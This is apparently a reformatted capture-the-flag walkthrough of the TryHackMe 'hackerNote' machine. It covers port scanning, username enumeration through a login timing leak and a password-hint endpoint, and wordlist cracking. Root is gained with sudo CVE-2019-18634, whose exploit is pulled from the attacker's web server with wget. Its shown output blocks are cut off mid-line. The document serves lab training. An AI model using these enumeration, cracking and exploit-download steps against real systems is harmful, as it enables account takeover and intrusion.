# hackerNote

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-75EF57EEA68DAB45`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: hackerNote.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/hackerNote.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

A custom webapp, introducing username enumeration, custom wordlists and a basic privilege escalation exploit.

## Concept

A custom webapp, introducing username enumeration, custom wordlists and a basic privilege escalation exploit.

## Objective

Reproduce the documented solution for hackerNote and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Reconnaissance
- Investigate
- Exploit
- Attack Passwords

## Tools

nmap, burpsuite, curl, wget, python, file, hashcat, hydra, git

## Phases

### recon: Reconnaissance

Start Machine You're presented with a machine. Your first step should be recon. Scan the machine with nmap, work out what's running. Answer the questions below Which ports are open? (in numerical order) 22,80,8080* What programming language is the backend written in? Use nmap -sV to fingerprint the service version. Go*

**Expected:** ┌──(witty㉿kali)-[~/Downloads]
└─$ rustscan -a {target_ip} --ulimit 5500 -b 65535 -- -A -Pn
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: https://discord.gg/GFrQsGy           :
: https://github.com/RustScan/RustScan :
 --------------------------------------
😵 https://admin.tryhackme.com

[~] The config file is expected to be at "/home/witty/.rustscan.toml"
[~] Automatically increasing ulimit value to 5500.
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
Open {target_ip}:22
Open {target_ip}:80
Open {target_ip}:8080
[~] Starting Script(s)
[>] Script to be run Some("nmap -vvv -p {{port}} {{ip}}")

Host discovery disabled (-Pn). All addresses will be marked 'up' and

### analysis: Investigate

Now that you know what's running, you need to investigate. With webapps, the normal process is to click around. Create an account, use the web app as a user would and play close attention to details. Answer the questions below Create your own user account Completed Log in to your account Completed Try and log in to an invalid user account Completed Try and log in to your account, with an incorrect password. Completed Notice the timing difference. This allows user enumeration There's another way

**Expected:** view-source:http://{target_ip}/main.js

console.log("Hello, World!");
async function postData(url = '', data = {}) {
    // Default options are marked with *
    const response = await fetch(url, {
        method: 'POST', // *GET, POST, PUT, DELETE, etc.
        cache: 'no-cache', // *default, no-cache, reload, force-cache, only-if-cached
        credentials: 'same-origin', // include, *same-origin, omit
        headers: {
            'Content-Type': 'application/json'
            // 'Content-Type': 'application/x-www-form-urlencoded',
        },
        redirect: 'follow', // manual, *follow, error
        referrerPolicy: 'no-referrer', // no-referrer, *client
        body: JSON.stringify(data) // body data type must match "Content-Type" header
    });
    return await response.json(); // parses JSON response into native JavaScript objects
}
async function getData(url = '') {
    // Default options are marked with *
    const response = await fetch(url, {
        method: 'GET', // *

### exploitation: Exploit

Use the timing attack Now that we know there's a timing attack, we can write a python script to exploit it. The first step is working out how login requests work. You can use Burpsuite for this, but I prefer to use Firefox dev tools as I don't have to configure any proxies. Here we can see the login is a POST request to /api/user/login. This means we can make this request using CURL, python or another programming language of your choice. In python, we can use this code and the Requests library t

```python
def login(username, password):
    if username in users: ##If it's a valid username
        login_status = check_password(password) ##This takes a noticeable amount of time
        if login_status:
            return new_session_token()
        else:
            return "Username or password incorrect"
    else:
        return "Username or password incorrect"
```

**Expected:** ┌──(witty㉿kali)-[/usr/…/wordlists/seclists/Usernames/Names]
└─$ head names.txt              
witty
aaliyah
aaren
aarika
aaron
aartjan
aarushi
abagael
abagail
abahri

using burp intruder

GET /api/user/passwordhint/§witty§ HTTP/1.1

Host: {target_ip}

User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:102.0) Gecko/20100101 Firefox/102.0

Accept: */*

Accept-Language: en-US,en;q=0.5

Accept-Encoding: gzip, deflate

Connection: close

Cache-Control: max-age=0

Response
HTTP/1.1 200 OK

Content-Type: application/json

Date: Thu, 16 Mar 2023 17:09:25 GMT

Content-Length: 32

Connection: close

{"hint":"a","username":"witty"}

Response

HTTP/1.1 200 OK

Content-Type: application/json

Date: Thu, 16 Mar 2023 17:12:29 GMT

Content-Length: 74

Connection: close

{"hint":"My favourite colour and my favourite number","username":"james"}

We found another username james :) (2 min)

┌──(witty㉿kali)-[/usr/…/wordlists/seclists/Usernames/Names]
└─$ cat hackernote.py  
#!/usr/bin/env python3
import sys

### exploitation: Attack Passwords

Download Task Files Next Step Now that we have a username, we need a password. Because the passwords are hashed with bcrypt and take a noticeable time to verify, bruteforcing with a large wordlist like rockyou is not feasible. Fortunately, this webapp has password hints! With the username that we found in the last step, we can retrieve the password hint. From this password hint, we can create a wordlist and (more) efficiently bruteforce the user's password. Create your wordlist The password hint

**Expected:** ┌──(witty㉿kali)-[~/Downloads]
└─$ unzip wordlists.zip 
Archive:  wordlists.zip
 extracting: colors.txt              
 extracting: numbers.txt

┌──(witty㉿kali)-[~/Downloads]
└─$ unzip hashcat-utils-1.9.zip 
Archive:  hashcat-utils-1.9.zip
5f4f35d94b0229c41e61b2fd369c016b71ff9641
   creating: hashcat-utils-1.9/
 extracting: hashcat-utils-1.9/.gitignore  
  inflating: hashcat-utils-1.9/CHANGES  
  inflating: hashcat-utils-1.9/LICENSE  
  inflating: hashcat-utils-1.9/README.md  
   creating: hashcat-utils-1.9/bin/
 extracting: hashcat-utils-1.9/bin/.hold  
   creating: hashcat-utils-1.9/src/
  inflating: hashcat-utils-1.9/src/Makefile  
  inflating: hashcat-utils-1.9/src/cap2hccapx.c  
  inflating: hashcat-utils-1.9/src/cleanup-rules.c  
  inflating: hashcat-utils-1.9/src/combinator.c  
  inflating: hashcat-utils-1.9/src/combinator3.c  
  inflating: hashcat-utils-1.9/src/combipow.c  
  inflating: hashcat-utils-1.9/src/cpu_rules.c  
  inflating: hashcat-utils-1.9/src/cpu_rules.h  
  inflati

### privilege_escalation: Escalate

Enumeration of privileges Now that you have an SSH session, you can grab the user flag. But that shouldn't be enough for you, you need root. A good first step for privilege escalation is seeing if you can run sudo. You have the password for the current user, so you can run the command: sudo -l This command tells you what commands you can run as the superuser with sudo. Unfortunately, the current user cannot run any commands as root. You may have noticed, however, that when you enter your passwor

**Expected:** james@hackernote:~$ sudo -l
[sudo] password for james: **********

**** CVE

┌──(witty㉿kali)-[~/Downloads]
└─$ cd sudo-cve-2019-18634   
                                                                                     
┌──(witty㉿kali)-[~/Downloads/sudo-cve-2019-18634]
└─$ ls
exploit  exploit.c  LICENSE  Makefile  README.md

┌──(witty㉿kali)-[~/Downloads/sudo-cve-2019-18634]
└─$ python3 -m http.server 1234
Serving HTTP on 0.0.0.0 port 1234 (http://0.0.0.0:1234/) ...
{target_ip} - - [16/Mar/2023 14:41:29] "GET /exploit HTTP/1.1" 200 -

james@hackernote:~$ cd /tmp
james@hackernote:/tmp$ wget http://{target_ip}:1234/exploit
--2023-03-16 18:41:31--  http://{target_ip}:1234/exploit
Connecting to {target_ip}:1234... connected.
HTTP request sent, awaiting response... 200 OK
Length: 841784 (822K) [application/octet-stream]
Saving to: ‘exploit’

exploit           100%[============>] 822.05K   284KB/s    in 2.9s    

2023-03-16 18:41:34 (284 KB/s) - ‘exploit’ saved [841784/841784]

james@hac

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `hackerNote.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/hackerNote.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
